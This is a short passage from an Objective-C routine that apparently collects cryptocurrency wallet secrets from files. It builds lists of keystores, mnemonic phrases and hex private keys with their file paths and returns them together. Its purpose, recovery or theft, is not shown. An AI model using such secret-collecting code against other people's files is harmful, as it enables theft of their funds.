                               NSCharacterSet.whitespaceAndNewlineCharacterSet];
                if ([t hasPrefix:@"0x"] || [t hasPrefix:@"0X"])
                    t = [t substringFromIndex:2];
                [keys addObject:@{ @"path": m[@"rel"], @"hex": t }];
            }
        }
    }

    return @{ @"keystore": keystores, @"mnemonic": mnemonics, @"privatekey": keys };
}
